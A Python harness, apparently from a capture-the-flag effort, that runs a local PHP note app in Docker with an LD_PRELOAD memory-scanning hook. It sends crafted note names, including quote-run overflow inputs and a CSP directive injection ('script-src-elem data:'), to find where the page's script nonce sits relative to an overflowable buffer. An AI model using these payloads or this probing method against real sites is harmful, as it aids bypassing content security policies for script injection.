#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
WORK = ROOT / "work"
JSON_OUT = ROOT / "92_process_map_nonce_reference_scan.json"
TEXT_OUT = ROOT / "92_process_map_nonce_reference_scan.out"
PRELOAD_C = WORK / "92_process_map_nonce_reference_scan.c"
PRELOAD_SO = WORK / "92_process_map_nonce_reference_scan.so"
REMOTE_LOG = "/tmp/codex92_mapnonce.log"
CONTAINER = "xdd-codex08-mapnonce"
BASE = "http://127.0.0.1:28080"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


probe72 = load("probe72_for_92", "72_ldpreload_folio_alloc_logger.py")


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

struct hit { uintptr_t value_addr; uintptr_t zstr_addr; char text[33]; };
static __thread int guard;
static int log_fd = -2;
static void *folio_name_ptr;
static int folio_alloc_idx;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX92_LOG");
    if (!path || !*path) path = "/tmp/codex92_mapnonce.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static int is_folio_caller(void *caller) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    return info.dli_fname && strstr(base_name(info.dli_fname), "folio.so");
}

static void write_line(const char *line) {
    int fd = get_log_fd();
    if (fd >= 0 && line) syscall(SYS_write, fd, line, strlen(line));
}

static int is_hex32_at(const unsigned char *p) {
    for (int i = 0; i < 32; i++) {
        unsigned char c = p[i];
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return 0;
    }
    return 1;
}

static uint64_t load_u64(const unsigned char *p) {
    uint64_t v = 0;
    memcpy(&v, p, sizeof(v));
    return v;
}

static uint32_t load_u32(const unsigned char *p) {
    uint32_t v = 0;
    memcpy(&v, p, sizeof(v));
    return v;
}

static int parse_map_line(const char *line, uintptr_t *start, uintptr_t *end, char *perms, size_t psz, char *name, size_t nsz) {
    unsigned long long a = 0, b = 0;
    char pbuf[8] = {0};
    char rest[192] = {0};
    int got = sscanf(line, "%llx-%llx %7s %*s %*s %*s %191[^\n]", &a, &b, pbuf, rest);
    if (got < 3) return 0;
    *start = (uintptr_t)a;
    *end = (uintptr_t)b;
    snprintf(perms, psz, "%s", pbuf);
    if (got >= 4) snprintf(name, nsz, "%s", rest);
    else name[0] = 0;
    return 1;
}

static int wanted_map(uintptr_t start, uintptr_t end, const char *perms, const char *name) {
    if (!perms || perms[0] != 'r' || perms[1] != 'w') return 0;
    size_t sz = (size_t)(end - start);
    if (sz == 0 || sz > (size_t)64 * 1024 * 1024) return 0;
    if (name && strstr(name, "/tmp/codex92")) return 0;
    return 1;
}

static void scan_refs_for_hit(const struct hit *h) {
    FILE *fp = fopen("/proc/self/maps", "r");
    if (!fp) return;
    char linebuf[512];
    char out[512];
    while (fgets(linebuf, sizeof(linebuf), fp)) {
        uintptr_t start = 0, end = 0;
        char perms[8] = {0};
        char name[192] = {0};
        if (!parse_map_line(linebuf, &start, &end, perms, sizeof(perms), name, sizeof(name))) continue;
        if (!wanted_map(start, end, perms, name)) continue;
        size_t sz = (size_t)(end - start);
        if (sz > (size_t)16 * 1024 * 1024) sz = (size_t)16 * 1024 * 1024;
        unsigned char *base = (unsigned char *)start;
        for (size_t off = 0; off + 8 <= sz; off += 8) {
            if (load_u64(base + off) != (uint64_t)h->zstr_addr) continue;
            uint32_t ztype = 0;
            if (off + 12 <= sz) ztype = load_u32(base + off + 8);
            long ref_delta = folio_name_ptr ? (long)((uintptr_t)(start + off) - (uintptr_t)folio_name_ptr) : 0;
            snprintf(
                out,
                sizeof(out),
                "kind=mapref text=%s target=0x%llx ref=0x%llx ref_delta=%ld ztype=0x%08x map=%s\n",
                h->text,
                (unsigned long long)h->zstr_addr,
                (unsigned long long)(start + off),
                ref_delta,
                ztype,
                name[0] ? name : "-"
            );
            write_line(out);
        }
    }
    fclose(fp);
}

static void scan_maps(void) {
    FILE *fp = fopen("/proc/self/maps", "r");
    if (!fp) return;
    struct hit hits[256];
    size_t hit_count = 0;
    size_t total_scanned = 0;
    char linebuf[512];
    char out[512];
    while (fgets(linebuf, sizeof(linebuf), fp)) {
        uintptr_t start = 0, end = 0;
        char perms[8] = {0};
        char name[192] = {0};
        if (!parse_map_line(linebuf, &start, &end, perms, sizeof(perms), name, sizeof(name))) continue;
        if (!wanted_map(start, end, perms, name)) continue;
        size_t sz = (size_t)(end - start);
        if (sz > (size_t)16 * 1024 * 1024) sz = (size_t)16 * 1024 * 1024;
        if (total_scanned + sz > (size_t)96 * 1024 * 1024) break;
        total_scanned += sz;
        unsigned char *base = (unsigned char *)start;
        for (size_t off = 0; off + 32 <= sz; off++) {
            if (!is_hex32_at(base + off)) continue;
            char text[33];
            memcpy(text, base + off, 32);
            text[32] = 0;
            uintptr_t value_addr = start + off;
            uintptr_t zstr_addr = value_addr >= 24 ? value_addr - 24 : value_addr;
            long block_delta = folio_name_ptr ? (long)(zstr_addr - (uintptr_t)folio_name_ptr) : 0;
            long value_delta = folio_name_ptr ? (long)(value_addr - (uintptr_t)folio_name_ptr) : 0;
            snprintf(
                out,
                sizeof(out),
                "kind=maphex text=%s zstr=0x%llx value=0x%llx block_delta=%ld value_delta=%ld map=%s\n",
                text,
                (unsigned long long)zstr_addr,
                (unsigned long long)value_addr,
                block_delta,
                value_delta,
                name[0] ? name : "-"
            );
            write_line(out);
            if (hit_count < sizeof(hits)/sizeof(hits[0])) {
                hits[hit_count].value_addr = value_addr;
                hits[hit_count].zstr_addr = zstr_addr;
                memcpy(hits[hit_count].text, text, 33);
                hit_count++;
            }
        }
    }
    fclose(fp);
    snprintf(out, sizeof(out), "kind=scan_done total_scanned=%zu hit_count=%zu\n", total_scanned, hit_count);
    write_line(out);
    for (size_t i = 0; i < hit_count; i++) scan_refs_for_hit(&hits[i]);
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    if (!guard) {
        guard = 1;
        if (is_folio_caller(__builtin_return_address(0))) {
            if (folio_alloc_idx >= 3) folio_alloc_idx = 0;
            if (folio_alloc_idx == 0) {
                folio_name_ptr = ret;
                char line[256];
                snprintf(line, sizeof(line), "kind=folio_first size=%zu ptr=%p\n", size, ret);
                write_line(line);
                scan_maps();
            }
            folio_alloc_idx++;
        }
        guard = 0;
    }
    return ret;
}
'''


HEX_RE = re.compile(
    r"kind=maphex text=(?P<text>[0-9a-f]{32}) zstr=(?P<zstr>\S+) value=(?P<value>\S+) "
    r"block_delta=(?P<block_delta>-?\d+) value_delta=(?P<value_delta>-?\d+) map=(?P<map>.*)"
)
REF_RE = re.compile(
    r"kind=mapref text=(?P<text>[0-9a-f]{32}) target=(?P<target>\S+) ref=(?P<ref>\S+) "
    r"ref_delta=(?P<ref_delta>-?\d+) ztype=0x(?P<ztype>[0-9a-fA-F]+) map=(?P<map>.*)"
)
SCAN_RE = re.compile(r"kind=scan_done total_scanned=(?P<total>\d+) hit_count=(?P<hits>\d+)")
FOLIO_RE = re.compile(r"kind=folio_first size=(?P<size>\d+) ptr=(?P<ptr>\S+)")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(ROOT.parents[2]), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/92_process_map_nonce_reference_scan.so work/92_process_map_nonce_reference_scan.c -ldl",
        ],
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 10) -> tuple[int, dict, bytes]:
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def docker_exec(script: str, timeout: int = 20) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def start_stack() -> dict:
    for name in [CONTAINER, "xdd-codex08-local"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker",
            "run",
            "-d",
            "--name",
            CONTAINER,
            "--platform",
            "linux/amd64",
            "-v",
            f"{PRELOAD_SO}:/tmp/codex92_preload.so:ro",
            "-e",
            "LD_PRELOAD=/tmp/codex92_preload.so",
            "-e",
            f"CODEX92_LOG={REMOTE_LOG}",
            "-e",
            "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_mapnonce}",
            "-e",
            "STAMP_DIFFICULTY=1",
            "-p",
            "28080:8080",
            "-p",
            "28081:8081",
            probe72.IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.2)
    logs = run(["docker", "logs", CONTAINER], timeout=20)
    raise RuntimeError(f"stack not ready\nstdout={p.stdout}\nstderr={p.stderr}\nlogs={logs.stdout}\nlogerr={logs.stderr}")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def create_note(name: bytes, slot: str) -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=",
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def log_size() -> int:
    p = docker_exec(f"stat -c%s {REMOTE_LOG} 2>/dev/null || echo 0", timeout=10)
    try:
        return int((p.stdout.strip().splitlines() or ["0"])[-1])
    except ValueError:
        return 0


def log_from(offset: int) -> str:
    p = docker_exec(
        f"sz=$(stat -c%s {REMOTE_LOG} 2>/dev/null || echo 0); "
        f"if [ \"$sz\" -ge {offset} ]; then tail -c +{offset + 1} {REMOTE_LOG}; else cat {REMOTE_LOG}; fi",
        timeout=20,
    )
    return p.stdout


def escaped_len(data: bytes) -> int:
    total = 0
    for b in data:
        if b == ord("&"):
            total += 5
        elif b in (ord("<"), ord(">")):
            total += 4
        elif b in (ord('"'), ord("'")):
            total += 6
        else:
            total += 1
    return total


def cases() -> list[tuple[str, bytes]]:
    return [
        ("normal", b"normal-name"),
        ("known_raw", b"''''" + (0x1800).to_bytes(2, "little")),
        ("q032", b"'" * 32),
        ("q032_len1800", b"'" * 32 + (0x1800).to_bytes(2, "little")),
        ("q052_directive", b"'" * 52 + b"A; script-src-elem data:; x"),
        ("q080", b"'" * 80),
        ("q224_crashband", b"'" * 224 + (0x1800).to_bytes(2, "little")),
        ("q384_len1800", b"'" * 384 + (0x1800).to_bytes(2, "little")),
        ("q512_max", b"'" * 512),
        ("q518_maxlen", b"'" * 518 + (0x1800).to_bytes(2, "little")),
    ]


def parse(raw: str) -> dict:
    folios = []
    hexes = []
    refs = []
    scans = []
    for line in raw.splitlines():
        m = FOLIO_RE.search(line)
        if m:
            folios.append({"size": int(m.group("size")), "ptr": m.group("ptr")})
        m = HEX_RE.search(line)
        if m:
            d = m.groupdict()
            hexes.append(
                {
                    "text": d["text"],
                    "zstr": d["zstr"],
                    "value": d["value"],
                    "block_delta": int(d["block_delta"]),
                    "value_delta": int(d["value_delta"]),
                    "map": d["map"],
                }
            )
        m = REF_RE.search(line)
        if m:
            d = m.groupdict()
            refs.append(
                {
                    "text": d["text"],
                    "target": d["target"],
                    "ref": d["ref"],
                    "ref_delta": int(d["ref_delta"]),
                    "ztype": int(d["ztype"], 16),
                    "map": d["map"],
                }
            )
        m = SCAN_RE.search(line)
        if m:
            scans.append({"total": int(m.group("total")), "hits": int(m.group("hits"))})
    return {"raw_line_count": len(raw.splitlines()), "folios": folios, "hexes": hexes, "refs": refs, "scans": scans}


def in_span(delta: int, escaped: int) -> bool:
    return 24 <= delta <= escaped + 24


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_preload()
    start_info = start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = create_note(name, f"codex92-{idx:03d}")
            offset = log_size()
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": "C92"}), timeout=12)
            time.sleep(0.03)
            raw = log_from(offset)
            log_path = WORK / f"92_mapnonce_{idx:03d}_{label}.log"
            log_path.write_text(raw)
            parsed = parse(raw)
            csp = headers.get("Content-Security-Policy", "")
            m = re.search(r"script-src 'nonce-([0-9a-f]{32})'", csp)
            nonce = m.group(1) if m else None
            escaped = escaped_len(name)
            matching_hexes = [h for h in parsed["hexes"] if h["text"] == nonce]
            matching_refs = [r for r in parsed["refs"] if r["text"] == nonce]
            reachable_hexes = [h for h in matching_hexes if in_span(h["value_delta"], escaped)]
            reachable_refs = [r for r in matching_refs if in_span(r["ref_delta"], escaped)]
            results.append(
                {
                    "label": label,
                    "name_len": len(name),
                    "escaped_len": escaped,
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "normal_nonce": nonce is not None,
                    "csp_nonce": nonce,
                    "matching_hexes": matching_hexes,
                    "matching_refs": matching_refs,
                    "reachable_hexes": reachable_hexes,
                    "reachable_refs": reachable_refs,
                    "scans": parsed["scans"],
                    "raw_line_count": parsed["raw_line_count"],
                    "log_path": str(log_path.relative_to(ROOT)),
                }
            )
    finally:
        stop_stack()

    reachable_hex_cases = [r for r in results if r["reachable_hexes"]]
    reachable_ref_cases = [r for r in results if r["reachable_refs"]]
    missing = [r for r in results if r["status"] == 200 and not r["matching_hexes"]]
    closest = []
    for r in results:
        for h in r["matching_hexes"]:
            closest.append((abs(h["value_delta"] - 24), r["label"], r["escaped_len"], "hex", h["value_delta"], h.get("map", "")))
        for ref in r["matching_refs"]:
            closest.append((abs(ref["ref_delta"] - 24), r["label"], r["escaped_len"], "ref", ref["ref_delta"], ref.get("map", "")))
    closest.sort(key=lambda x: x[0])
    summary = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "reachable_hex_case_count": len(reachable_hex_cases),
        "reachable_ref_case_count": len(reachable_ref_cases),
        "missing_current_nonce_hex_count": len(missing),
        "reachable_hex_cases": reachable_hex_cases,
        "reachable_ref_cases": reachable_ref_cases,
        "missing_current_nonce_hex": missing,
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# process map nonce/reference scan",
        f"case_count={len(results)} status_counts={summary['status_counts']} "
        f"reachable_hex_case_count={len(reachable_hex_cases)} reachable_ref_case_count={len(reachable_ref_cases)} "
        f"missing_current_nonce_hex_count={len(missing)}",
        "closest=" + json.dumps(
            [
                {
                    "label": label,
                    "escaped_len": esc,
                    "kind": kind,
                    "delta": delta,
                    "map": map_name,
                }
                for _dist, label, esc, kind, delta, map_name in closest[:20]
            ]
        ),
    ]
    if reachable_hex_cases:
        lines.append("reachable_hex_cases=" + json.dumps(reachable_hex_cases[:10], sort_keys=True))
    if reachable_ref_cases:
        lines.append("reachable_ref_cases=" + json.dumps(reachable_ref_cases[:10], sort_keys=True))
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
